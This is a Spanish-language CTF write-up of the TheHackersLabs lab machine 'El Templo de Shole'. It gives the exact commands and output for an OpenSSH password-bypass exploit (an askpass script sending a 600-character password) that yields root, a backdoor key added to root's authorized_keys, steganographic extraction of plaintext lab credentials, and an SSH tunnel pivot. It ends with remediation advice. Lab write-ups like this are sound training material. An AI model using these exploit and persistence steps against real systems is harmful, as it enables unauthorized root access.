---
title: "TheHackersLabs: El Templo de Shole"
date: 2026-12-28
draft: false
plataforma: "The Hackers Labs"
tags: ["ctf", "thehackerslabs", "openssh", "cve-2026-123158", "musl", "alpine", "esteganografia", "stegseek", "pivoting", "ssh-tunneling", "credential-reuse"]
categories: ["writeups"]
summary: "Recorrido completo de la máquina El Templo de Shole de TheHackersLabs: explotación de un bypass de autenticación por contraseña en OpenSSH 10.3 compilado sin PAM sobre musl libc, extracción de credenciales mediante esteganografía en dos niveles, pivote hacia un servicio SSH interno en loopback y escalada a root por reutilización de credenciales."
sistema: ["linux"]
dificultad: "avanzado"
---

*Un recorrido completo de la máquina El Templo de Shole, detallando la explotación de un bypass de autenticación por contraseña en OpenSSH 10.3 compilado sin PAM sobre musl libc (CVE-2026-123158), la recopilación de credenciales ocultas mediante esteganografía steghide en dos niveles, el pivote hacia un segundo servicio SSH accesible únicamente desde el loopback del objetivo y la escalada de privilegios por reutilización de credenciales en el contexto interno.*

**Publicado el 28 de diciembre de 2026 · Por Ne0t3k · 12 minutos de lectura**

La máquina El Templo de Shole de TheHackersLabs plantea una cadena de ataque que arranca con un escaneo de superficie convencional — cuyo servicio web resulta ser un señuelo deliberado — y termina con control total de dos contextos de ejecución. El punto de entrada es CVE-2026-123158 ("sshole"), un bypass de autenticación por contraseña en OpenSSH 10.3 compilado sin PAM sobre musl libc, que concede acceso directo como root al sistema anfitrión. A partir de ahí, la extracción de credenciales ocultas en imágenes mediante steghide conduce a un segundo servicio SSH escuchando únicamente en el loopback, correspondiente a un contexto aislado en otro namespace, donde la reutilización de credenciales permite alcanzar la flag de root.

IP objetivo: `10.0.2.15`. IP atacante: `10.0.2.3`. Las flags se muestran parcialmente censuradas para no facilitar la resolución directa a terceros; el objetivo de este artículo es documentar la metodología, no las respuestas.

## Reconocimiento — Escaneo de puertos

Un escaneo null sobre el segmento localiza el objetivo y ofrece una primera aproximación a su superficie:

<pre class="term-log">
<span class="cmd">$ nmap -sN 10.0.2.0/24</span>
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-28 17:21 +0100
Nmap scan report for 10.0.2.15
Host is up (0.0014s latency).
Not shown: 998 closed tcp ports (reset)
PORT   STATE         SERVICE
<span class="hl">22/tcp open|filtered ssh</span>
<span class="hl">80/tcp open|filtered http</span>
MAC Address: 08:00:27:49:3C:AF (Oracle VirtualBox virtual NIC)
</pre>

**Desglose de parámetros:**

- `-sN`: escaneo null; envía paquetes TCP sin ningún flag activo. No completa handshake alguno: nmap deduce el estado por la ausencia de RST, de ahí el resultado `open|filtered`. Es orientativo, no concluyente.

La confirmación se obtiene con un escaneo SYN sobre el rango completo, con detección de versión, scripts por defecto y fingerprinting de sistema operativo:

<pre class="term-log">
<span class="cmd">$ nmap -sSV -A -p- --open -n -Pn 10.0.2.15</span>
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-28 17:24 +0100
Nmap scan report for 10.0.2.15
Host is up (0.00054s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE VERSION
<span class="hl">22/tcp open  ssh     OpenSSH 10.3 (protocol 2.0)</span>
<span class="hl">80/tcp open  http    Apache httpd 2.4.66 ((Debian))</span>
|_http-title: Apache2 Debian Default Page: It works
|_http-server-header: Apache/2.4.66 (Debian)
MAC Address: 08:00:27:49:3C:AF (Oracle VirtualBox virtual NIC)
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: <span class="hl">Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)</span>
Network Distance: 1 hop
TRACEROUTE
HOP RTT ADDRESS
1   0.54 ms 10.0.2.15

Nmap done: 1 IP address (1 host up) scanned in 17.23 seconds
</pre>

**Desglose de parámetros:**

- `-sS`: escaneo SYN (semiabierto); confirma los puertos por respuesta `syn-ack`, a diferencia del escaneo null anterior.
- `-sV`: detección de versión de servicio mediante fingerprinting (redundante respecto a `-A`, que ya la incluye, pero inocuo).
- `-A`: modo agresivo; combina detección de SO, detección de versión, scripts NSE por defecto y traceroute.
- `-p-`: rango completo de puertos (1-65535).
- `--open`: muestra únicamente puertos en estado abierto.
- `-n`: desactiva la resolución DNS inversa.
- `-Pn`: omite la fase de descubrimiento de host, tratando el objetivo como activo.

El escaneo revela dos puertos abiertos:

- **Puerto 22 (SSH)**: OpenSSH 10.3, versión reciente del daemon.
- **Puerto 80 (HTTP)**: Apache 2.4.66 sirviendo la página por defecto de Debian.

El dato relevante es la línea de detección de SO: las coincidencias con OpenWrt y MikroTik RouterOS corresponden a sistemas Linux construidos sobre **musl libc** en lugar de glibc, firma característica de Alpine Linux. Esta pista resultará determinante en la fase de explotación. Como evidencia adicional, se captura el banner SSH de forma directa:

<pre class="term-log">
<span class="cmd">$ echo "" | nc -w 3 10.0.2.15 22</span>
<span class="hl">SSH-2.0-OpenSSH_10.3</span>
Invalid SSH identification string.
</pre>

**Desglose de parámetros:**

- `-w 3`: timeout de 3 segundos; cierra la conexión tras recibir el banner en lugar de quedar a la espera.

El mensaje `Invalid SSH identification string` es la respuesta del servidor ante una línea de identificación vacía; es ruido esperado y no indica error.

## Web — Análisis del servicio HTTP

Se examinan las cabeceras y la huella tecnológica de la página servida:

<pre class="term-log">
<span class="cmd">$ curl -sI http://10.0.2.15/</span>
HTTP/1.1 200 OK
Date: Mon, 28 Dec 2026 16:26:56 GMT
Server: Apache/2.4.66 (Debian)
<span class="hl">Last-Modified: Wed, 16 Oct 2024 11:07:28 GMT</span>
ETag: "29cd-6249613556da9"
Accept-Ranges: bytes
<span class="hl">Content-Length: 10701</span>

<span class="cmd">$ whatweb -a 3 http://10.0.2.15/</span>
http://10.0.2.15 [200 OK] Apache[2.4.66], Country[RESERVED][ZZ], HTTPServer[Debian Linux][Apache/2.4.66 (Debian)], IP[10.0.2.15], Title[Apache2 Debian Default Page: It works]
</pre>

**Desglose de parámetros:**

- `curl -sI`: `-I` solicita únicamente las cabeceras (HEAD); `-s` suprime la barra de progreso.
- `whatweb -a 3`: nivel de agresividad 3, el máximo, que combina pruebas activas y pasivas de fingerprinting.

Las cabeceras revelan un `Content-Length` de 10701 bytes y un `Last-Modified` de octubre de 2024, valores correspondientes a la página por defecto del paquete Apache de Debian sin modificaciones. Se descarta contenido oculto mediante fuerza bruta de rutas:

<pre class="term-log">
<span class="cmd">$ ffuf -u http://10.0.2.15/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-large-words.txt -fc 404 -ic -c</span>
.htaccess     [Status: 403, Size: 314, Words: 21, Lines: 10, Duration: 4ms]
.htpasswd     [Status: 403, Size: 314, Words: 21, Lines: 10, Duration: 1ms]
.html.old     [Status: 403, Size: 314, Words: 21, Lines: 10, Duration: 17ms]
.html.bak     [Status: 403, Size: 314, Words: 21, Lines: 10, Duration: 16ms]
server-status [Status: 403, Size: 314, Words: 21, Lines: 10, Duration: 3ms]
<span class="hl">:: Progress: [119600/119600] :: Job [1/1] :: 2325 req/sec :: Duration: [0:01:00] :: Errors: 0 ::</span>
</pre>

**Desglose de parámetros:**

- `-u http://10.0.2.15/FUZZ`: la palabra `FUZZ` marca el punto de inserción de cada entrada de la wordlist.
- `-w`: ruta de la wordlist empleada.
- `-fc 404`: filtra por código de estado las respuestas 404.
- `-ic`: ignora las líneas de comentario de la wordlist.

Los resultados en estado 403 y tamaño uniforme de 314 bytes son falsos positivos previsibles: las entradas `.ht*` responden así por la directiva global de Apache que deniega el acceso a dotfiles, y la familia `.html.*` procede de **mod_negotiation** (MultiViews) resolviendo prefijos contra el `index.html` existente. `server-status` responde 403 por encontrarse restringido a localhost en la configuración por defecto. No existe ningún recurso real: el servicio web actúa como señuelo y el vector de ataque es el servicio SSH.

## Explotación — CVE-2026-123158 ("sshole")

CVE-2026-123158 es un bypass de autenticación por contraseña que afecta a OpenSSH compilado sin PAM sobre musl libc. El mecanismo opera del siguiente modo:

1. La cuenta objetivo presenta `*` en el campo de contraseña de `/etc/shadow`, valor que en condiciones normales inhabilita el inicio de sesión por contraseña, pues `crypt()` nunca genera un hash igual a `*`.
2. Con una contraseña de longitud extrema, la implementación de `crypt()` de musl, en este contexto de compilación, puede devolver literalmente la cadena `"*"`.
3. OpenSSH compara el resultado con el valor del shadow (`"*" == "*"`), la comparación resulta afirmativa y se concede la sesión.

No se trata de fuerza bruta: el contenido de la contraseña es irrelevante y solo la longitud interviene. Además, el comportamiento es probabilístico: un mismo intento puede ser rechazado en el primer prompt y aceptado en uno posterior **de la misma conexión**.

### Intento fallido: sshpass

La primera aproximación automatizada emplea sshpass con una contraseña de 600 caracteres:

<pre class="term-log">
<span class="cmd">$ PASS=$(python3 -c "print('N'*600)")</span>
<span class="cmd">$ sshpass -v -p "$PASS" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PubkeyAuthentication=no -o PreferredAuthentications=password -o NumberOfPasswordPrompts=3 root@10.0.2.15 'id' 2&gt;&amp;1 | grep -Ei "password|denied|tries|disconnect"</span>
debug1: Authentications that can continue: publickey,password,keyboard-interactive
debug1: Next authentication method: password
SSHPASS: searching for password prompt using match "assword"
root@10.0.2.15's password:
SSHPASS: detected prompt. Sending password.
debug1: Authentications that can continue: publickey,password,keyboard-interactive
Permission denied, please try again.
root@10.0.2.15's password:
<span class="hl">SSHPASS: detected prompt, again. Wrong password. Terminating.</span>
</pre>

La salida en modo verbose revela la causa del fallo: sshpass interpreta el segundo prompt como señal de contraseña incorrecta y **abandona la conexión** (`Wrong password. Terminating.`). En consecuencia, cada conexión constituye un único intento de autenticación, cuando la naturaleza probabilística del bypass exige responder a los reprompts. Barridos de longitud entre 128 y 4096 caracteres, espaciados 15-20 segundos para no activar el mecanismo `PerSourcePenalties` de OpenSSH 10.3 (que penaliza la IP de origen tras múltiples fallos), fracasan por el mismo motivo.

### Intento exitoso: SSH_ASKPASS

OpenSSH 8.4 y versiones posteriores permiten delegar la contraseña en un programa auxiliar (*askpass*) que el cliente invoca en **cada** petición de contraseña, incluidos los reprompts:

<pre class="term-log">
<span class="cmd">$ cat > /tmp/ask.sh &lt;&lt;'EOF'
#!/bin/sh
python3 -c "print('N'*600)"
EOF</span>
<span class="cmd">$ chmod +x /tmp/ask.sh</span>

<span class="cmd">$ SSH_ASKPASS=/tmp/ask.sh SSH_ASKPASS_REQUIRE=force setsid -w ssh -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=3 root@10.0.2.15</span>
Permission denied, please try again.
<span class="hl-green">Welcome to Alpine!

The Alpine Wiki contains a large amount of how-to guides and general
information about administrating Alpine systems.
See &lt;https://wiki.alpinelinux.org/&gt;.

eltemplodeshole:~# id && whoami
uid=0(root) gid=0(root) groups=0(root),0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)
root</span>
</pre>

**Desglose de parámetros:**

- `SSH_ASKPASS=/tmp/ask.sh`: ruta del helper ejecutable que ssh invoca para obtener la contraseña; se ejecuta de nuevo en cada reprompt, comportamiento opuesto al de sshpass.
- `SSH_ASKPASS_REQUIRE=force` (OpenSSH ≥ 8.4): obliga al uso del helper incluso con terminal interactiva y sin variable `DISPLAY`.
- `setsid -w`: ejecuta ssh en una sesión nueva sin terminal de control; `-w` hace que setsid espere y propague su código de salida. Con `force` es opcional, pero conserva compatibilidad con clientes que lo requieran.
- `-o PubkeyAuthentication=no`: evita la oferta previa de claves locales, que podría consumir intentos del límite `MaxAuthTries` antes del primer prompt de contraseña.
- `-o NumberOfPasswordPrompts=3`: fuerza tres prompts por conexión, maximizando las oportunidades del bypass probabilístico sin abrir conexiones adicionales sujetas a `PerSourcePenalties`.

La sesión se concede en el segundo prompt: el `Permission denied` inicial forma parte del comportamiento esperado del exploit. El banner `Welcome to Alpine!` confirma la hipótesis de musl planteada en el reconocimiento, y la shell resultante corresponde directamente a root.

## Post-explotación — Enumeración del host y flag de usuario

<pre class="term-log">
<span class="cmd">eltemplodeshole:~# grep -E 'root|shole|marylin' /etc/shadow</span>
<span class="hl">root:*::0:::::</span>
shole:*:20764:0:99999:7:::

<span class="cmd">eltemplodeshole:~# grep authsource /etc/passwd /etc/shadow</span>
/etc/passwd:authsource:x:1001:1001::/home/authsource:/bin/sh
/etc/shadow:authsource:$6$DRxjzibhg1kCiPq8$UTZNOPicnJ89PhEY1...:20764:0:99999:7:::

<span class="cmd">eltemplodeshole:~# ls -la /home/ /home/shole/</span>
/home/:
total 16
drwxr-xr-x    1 root       root          4096 Nov 10 00:41 .
drwxr-xr-x    1 root       root          4096 Nov 10 00:41 ..
drwxr-sr-x    2 authsource authsource    4096 Nov 10 00:41 authsource
drwxr-sr-x    1 shole      shole         4096 Nov 10 00:41 shole

/home/shole/:
total 2896
drwxr-sr-x    1 shole    shole         4096 Nov 10 00:41 .
drwxr-xr-x    1 root     root          4096 Nov 10 00:41 ..
-rw-r--r--    1 shole    shole      <span class="hl">2951657</span> Nov  9 23:39 shole.jpg
-rw-r--r--    1 shole    shole           24 Nov  9 23:40 user.txt

<span class="cmd">eltemplodeshole:~# cat /home/shole/user.txt</span>
<span class="hl-green">THL{sh0l3_h3r...}</span>
</pre>

La entrada `root:*` en `/etc/shadow` constituye la evidencia directa del mecanismo explotado. La flag de usuario se localiza en `/home/shole/user.txt`. Junto a ella, `shole.jpg` presenta un tamaño de 2.951.657 bytes, anómalo para una imagen JPEG y sospechoso de contener datos ocultos. No existe cuenta `marylin` en el host; en su lugar figura `authsource`, con hash SHA-512 (`$6$`) válido.

<pre class="term-log">
<span class="cmd">eltemplodeshole:~# netstat -tlnp</span>
Active Internet connections (only servers)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      1/sshd_config [list
tcp        0      0 <span class="hl">127.0.0.1:39601</span>         0.0.0.0:*               LISTEN      <span class="hl">-</span>
tcp        0      0 <span class="hl">127.0.0.1:2222</span>          0.0.0.0:*               LISTEN      <span class="hl">-</span>
tcp        0      0 :::80                   :::*                    LISTEN      -
tcp        0      0 :::22                   :::*                    LISTEN      1/sshd_config [list

<span class="cmd">eltemplodeshole:~# ps aux</span>
PID   USER     TIME  COMMAND
    1 root      0:00 <span class="hl">sshd: /opt/openssh/sbin/sshd -D -e -f /opt/openssh/etc/sshd_config [listener] 0 of 10-100 startups</span>
  ...

<span class="cmd">eltemplodeshole:~# echo "" | busybox nc -w 2 127.0.0.1 2222</span>
<span class="hl">SSH-2.0-OpenSSH_10.3</span>

<span class="cmd">eltemplodeshole:~# echo "" | busybox nc -w 2 127.0.0.1 39601</span>
<span class="hl">HTTP/1.1 400 Bad Request</span>
</pre>

**Desglose de parámetros:**

- `netstat -tlnp`: `-t` TCP, `-l` solo sockets en escucha, `-n` sin resolución de nombres, `-p` proceso asociado.
- `busybox nc -w 2`: netcat del entorno BusyBox de Alpine, con timeout de 2 segundos para capturar el banner sin bloquearse.

La enumeración revela dos servicios adicionales limitados al loopback: un segundo SSH en `127.0.0.1:2222` y un servicio HTTP en `127.0.0.1:39601`, este último no identificado y ajeno a la cadena de explotación. Ambos muestran `-` en la columna de proceso, mientras el sshd del puerto 22 sí resuelve; ejecutándose como root, esta diferencia indica procesos residentes en **otro namespace de PID**, lo que sugiere un contenedor que comparte la pila de red del host. Además, `ps` muestra el sshd expuesto ejecutándose desde `/opt/openssh/sbin/sshd`, una compilación manual fuera de las rutas estándar coherente con la build sin PAM vulnerable.

## Persistencia — Clave SSH temporal

Dado el carácter probabilístico del bypass, se despliega una clave efímera para evitar reexplotar el CVE en cada operación:

<pre class="term-log">
<span class="cmd">$ ssh-keygen -t ed25519 -f ~/.ssh/shole_temple -N ""</span>
Generating public/private ed25519 key pair.
The key fingerprint is:
SHA256:Kfs4uURWKMANG6XjK036i+cH/1oPODFFtNVsk4X1Vg4 kali@ne0t3k

<span class="cmd">$ cat ~/.ssh/shole_temple.pub</span>
<span class="hl">ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIbdgwL99KvQKmOxo1nBdftWzslu8eYT0Jz55aJit1iR kali@ne0t3k</span>

<span class="cmd">eltemplodeshole:~# echo "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIbdgwL99KvQKmOxo1nBdftWzslu8eYT0Jz55aJit1iR kali@ne0t3k" >> /root/.ssh/authorized_keys</span>

<span class="cmd">$ ssh -i ~/.ssh/shole_temple -o IdentitiesOnly=yes root@10.0.2.15 'id'</span>
<span class="hl-green">uid=0(root) gid=0(root) groups=0(root),0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)</span>
</pre>

**Desglose de parámetros:**

- `ssh-keygen -t ed25519 -N ""`: genera un par de claves Ed25519 sin passphrase, adecuado para uso automatizado de corta duración en laboratorio.
- `ssh -i ... -o IdentitiesOnly=yes`: `-i` selecciona la clave privada empleada; `IdentitiesOnly=yes` impide que el agente SSH ofrezca otras identidades adicionales.

El acceso por clave habilita exfiltración mediante `scp` y tunelizado mediante `-L` sobre un canal cifrado, sin interacción posterior con el mecanismo vulnerable. Al tratarse de una persistencia limitada al ejercicio, la clave se retira al finalizar (`sed -i '/kali@ne0t3k/d' /root/.ssh/authorized_keys`).

## Esteganografía — Extracción de credenciales desde shole.jpg

La imagen se exfiltra al equipo atacante y se procesa con stegseek:

<pre class="term-log">
<span class="cmd">$ mkdir -p ~/shole && cd ~/shole</span>
<span class="cmd">$ scp -i ~/.ssh/shole_temple -o IdentitiesOnly=yes root@10.0.2.15:/home/shole/shole.jpg .</span>
shole.jpg                                     100% 2882KB  39.5MB/s   00:00
<span class="cmd">$ md5sum shole.jpg</span>
<span class="hl">87e09535cf13db999cb5652461c6e470  shole.jpg</span>

<span class="cmd">$ stegseek shole.jpg</span>
StegSeek 0.6 - [ https://github.com/RickdeJager/StegSeek ]

[i] Found passphrase: ""
[i] Original filename: "secret_shole.txt".
[i] Extracting to "shole.jpg.out".

<span class="cmd">$ cat shole.jpg.out</span>
=== Pivote interno ===
Hay un segundo SSH escuchando en la propia maquina (loopback):
  ssh <span class="hl">marylin</span>@127.0.0.1 -p 2222
  password: <span class="hl">c0ld_brew_2026</span>
</pre>

stegseek identifica datos incrustados mediante steghide con passphrase vacía y los extrae en segundos. El documento recuperado contiene las credenciales del servicio SSH interno detectado en la enumeración: usuario `marylin`, contraseña `c0ld_brew_2026`, puerto `127.0.0.1:2222`. La ausencia de `marylin` en el shadow del host confirma que la cuenta pertenece al contexto aislado.

## Movimiento lateral — Pivote hacia el SSH interno

El servicio del puerto 2222 solo es alcanzable desde el loopback del objetivo. Se establece un reenvío local de puertos sobre la sesión root estabilizada:

<pre class="term-log">
<span class="cmd">$ ssh -i ~/.ssh/shole_temple -o IdentitiesOnly=yes -N -f -L 127.0.0.1:2222:127.0.0.1:2222 root@10.0.2.15</span>

<span class="cmd">$ echo "" | nc -w 2 127.0.0.1 2222</span>
<span class="hl">SSH-2.0-OpenSSH_10.3</span>

<span class="cmd">$ sshpass -p 'c0ld_brew_2026' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -p 2222 marylin@127.0.0.1</span>
<span class="hl-green">Welcome to Alpine!
TheHackersLabs:~$ id && hostname
uid=1000(marylin) gid=1000(marylin) groups=1000(marylin)
TheHackersLabs</span>
TheHackersLabs:~$ ls -la
total 80
drwxr-sr-x    1 marylin  marylin       4096 Dec 28 17:37 .
drwxr-xr-x    1 root     root          4096 Nov 10 00:41 ..
-rw-------    1 marylin  marylin         22 Dec 28 17:37 .ash_history
-rw-r--r--    1 marylin  marylin      <span class="hl">62477</span> Nov  9 23:46 root.jpg
TheHackersLabs:~$ cat /etc/passwd | grep -E 'marylin|root'
root:x:0:0:root:/root:/bin/sh
marylin:x:1000:1000::/home/marylin:/bin/sh
</pre>

**Desglose de parámetros:**

- `-L 127.0.0.1:2222:127.0.0.1:2222`: reenvío local; el puerto 2222 del equipo atacante se enlaza, a través del túnel cifrado, con el puerto 2222 del loopback del objetivo.
- `-N -f`: no ejecuta shell remota y envía el proceso a segundo plano, dejando la conexión como reenvío puro.

El hostname del nuevo contexto (`TheHackersLabs`) y su `/etc/passwd` propio, donde sí existe la cuenta `marylin`, confirman la hipótesis del contenedor en namespace separado planteada durante la enumeración. En este contexto sshpass es adecuado, pues la contraseña es válida y la autenticación se resuelve en el primer prompt.

## Esteganografía — Extracción de la credencial de root desde root.jpg

En el directorio personal de marylin se localiza `root.jpg`, de 62.477 bytes. Se exfiltra a través del túnel empleando `scp` sobre el propio servicio SSH interno:

<pre class="term-log">
<span class="cmd">$ sshpass -p 'c0ld_brew_2026' scp -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -P 2222 marylin@127.0.0.1:/home/marylin/root.jpg .</span>
<span class="cmd">$ md5sum root.jpg</span>
<span class="hl">2f54c633c23f4c16a01f685398887656  root.jpg</span>

<span class="cmd">$ stegseek root.jpg</span>
StegSeek 0.6 - [ https://github.com/RickdeJager/StegSeek ]

[i] Found passphrase: ""
[i] Original filename: "secret_root.txt".
[i] Extracting to "root.jpg.out".

<span class="cmd">$ cat root.jpg.out</span>
=== Escalada a root ===
La contrasena de root de esta maquina es:
  <span class="hl">T3mpl0Sh0l3R00t</span>
Reutilizala para entrar como root por el mismo SSH:
  ssh root@127.0.0.1 -p 2222
</pre>

**Desglose de parámetros:**

- `scp -P 2222`: a diferencia de `ssh`, scp recibe el puerto con `-P` mayúscula; fuente habitual de errores en operativa.

El documento extraído indica la contraseña de root del contexto interno (`T3mpl0Sh0l3R00t`) y su reutilización sobre el mismo servicio SSH.

## Flags — Acceso root en el contexto interno

Se autentica como root en el servicio interno con la credencial reutilizada:

<pre class="term-log">
<span class="cmd">$ sshpass -p 'T3mpl0Sh0l3R00t' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -p 2222 root@127.0.0.1</span>
<span class="hl-green">Welcome to Alpine!
TheHackersLabs:~# id && hostname
uid=0(root) gid=0(root) groups=0(root),0(root),1(bin),2(daemon),3(sys),4(adm),6(disk),10(wheel),11(floppy),20(dialout),26(tape),27(video)
TheHackersLabs
TheHackersLabs:~# cat /root/root.txt
THL{m4ryl1n_h3r...}</span>
</pre>

Control administrativo total confirmado en ambos contextos: root en el sistema anfitrión mediante CVE-2026-123158 y root en el contexto interno mediante reutilización de credenciales. Flag de root localizada en `/root/root.txt`.

## Conclusión

La cadena de compromiso combina cuatro fallos encadenados: una comparación de hashes defectuosa entre la implementación de `crypt()` de musl y el valor `*` del shadow en una compilación de OpenSSH sin PAM (`*` == `*`), credenciales protegidas únicamente por ocultación en contenedores steghide sin passphrase, un servicio privilegiado restringido a loopback que otorga una falsa sensación de aislamiento, y reutilización de credenciales entre contextos de ejecución. Como medidas correctivas: actualización de OpenSSH y musl y compilación con soporte PAM (`UsePAM yes`), deshabilitación del inicio de sesión directo de root (`PermitRootLogin no`) y verificación de que las cuentas con `*` en shadow no resulten accesibles mediante el bypass, sustitución de secretos incrustados en archivos por un gestor dedicado (Vault, sops) con una credencial por servicio y política de rotación, y adopción de autenticación fuerte también en servicios internos, complementada con fail2ban y autenticación basada en claves o MFA en lugar de contraseñas.

## Certificado de máquina completada

![Certificado de finalización — El Templo de Shole (The Hackers Labs)](/images/el-templo-de-shole/certificado-neotek-el-templo-de-shole.png)
